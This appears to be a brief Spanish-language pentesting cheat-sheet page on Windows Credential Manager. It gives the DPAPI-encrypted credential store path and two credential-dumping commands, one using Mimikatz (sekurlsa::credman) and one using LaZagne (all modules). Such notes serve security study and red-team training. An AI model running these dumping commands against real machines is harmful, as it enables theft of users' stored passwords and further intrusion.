# Credential Manager

Almacena y administra de forma segura credenciales como nombres de usuario, contraseñas, certificados utilizados para iniciar sesión en sitios web, recursos de red o varias aplicaciones o servicios.

* Encriptado usando DPAPI

```sh
C:\Users\<UserName>\AppData\Local\Microsoft\Credentials
```

## Credential Manager - Control Panel

<figure><img src="../../../.gitbook/assets/image (11).png" alt=""><figcaption></figcaption></figure>

## Credential Manager - Dumping: Mimikatz

```sh
./mimikatz.exe sekurlsa::credman
```

## Credential Manager - Dumping: LaZagne

```sh
python3 laZagne.py all
```
